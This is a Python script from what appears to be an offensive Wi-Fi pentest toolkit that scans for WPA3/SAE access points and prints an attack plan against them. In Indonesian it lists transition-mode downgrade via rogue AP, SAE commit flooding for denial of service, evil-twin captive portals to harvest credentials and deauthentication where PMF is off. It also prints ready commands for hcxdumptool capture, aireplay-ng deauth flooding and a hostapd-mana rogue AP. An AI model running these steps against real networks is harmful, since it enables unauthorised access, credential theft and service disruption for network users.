#!/usr/bin/env python3
"""offensive-wpa3-sae - what still works against WPA3.

Detects SAE/transition-mode APs from a scan, prints the downgrade path for
transition mode, and states plainly which attacks are real versus which are
paper. WPA3-SAE itself has no offline crack: the attack surface is the client
and the transition mode.
"""
import argparse
import os
import re
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

ATTACKS = {
    "transition-downgrade": "AP mengiklankan WPA2+WPA3 -> paksa client ke WPA2 PSK "
                            "dengan rogue AP, lalu tangkap handshake WPA2",
    "dragonblood": "serangan offline terhadap SAE (side-channel) sudah dipatch "
                   "di wpa_supplicant/IOS >= 2019.07; sekarang praktis hanya DoS",
    "sae-dos": "commit-request flooding menyebabkan AP menolak client sah (DoS)",
    "evil-twin": "client WPA3 tetap menyambung ke SSID ganda tanpa PMF wajib -> "
                 "captive portal untuk kredensial",
    "pmf-bypass": "PMF wajib mematikan deauth; tanpa PMF, deauth masih jalan",
}


def parse_scan(path):
    aps = []
    for line in open(path, encoding="utf-8", errors="ignore"):
        if "WPA3" in line or "SAE" in line:
            m = re.match(r"\s*([0-9A-Fa-f:]{17})", line)
            aps.append({"bssid": m.group(1) if m else "?", "raw": line.strip()[:120]})
        elif "WPA2" in line and "WPA3" not in line:
            pass
    return aps


def run(a):
    log.banner("wpa3-sae")
    if a.scan and os.path.isfile(a.scan):
        aps = parse_scan(a.scan)
        log.ok(f"{len(aps)} AP WPA3/SAE di scan")
        for ap in aps[:10]:
            log.raw(f"  {ap['bssid']}  {ap['raw']}")
        if not aps:
            log.info("tidak ada WPA3 di scan ini -> target WPA2 klasik")
    else:
        log.info("scan tidak diberikan; ini rencana bermain untuk target WPA3")

    print()
    for k, v in ATTACKS.items():
        log.raw(f"  {k:<22} {v}")

    print()
    log.info("perintah kunci")
    for line in (
        "sudo hcxdumptool -i wlan0mon -o sae.pcapng --enable_status=1",
        "hcxpcapngtool -o sae.22000 sae.pcapng   # hanya berisi WPA2/PMKID",
        "sudo aireplay-ng --deauth 10 -a <bssid> wlan0mon   # gagal kalau PMF wajib",
        "sudo hostapd-mana mana.conf            # rogue AP untuk client WPA3",
    ):
        log.raw("    " + line)

    log.warn("tidak ada jalur crack offline untuk SAE murni. Kalau target hanya "
             "WPA3, yang realistis: rogue AP + client, atau serang infra lain")
    if a.evidence:
        log.evidence(a.evidence, "wpa3.jsonl", {"aps": len(parse_scan(a.scan))
                                                if a.scan else 0})
    return 0


def add_args(p):
    p.add_argument("--scan", default="")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_wpa3", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
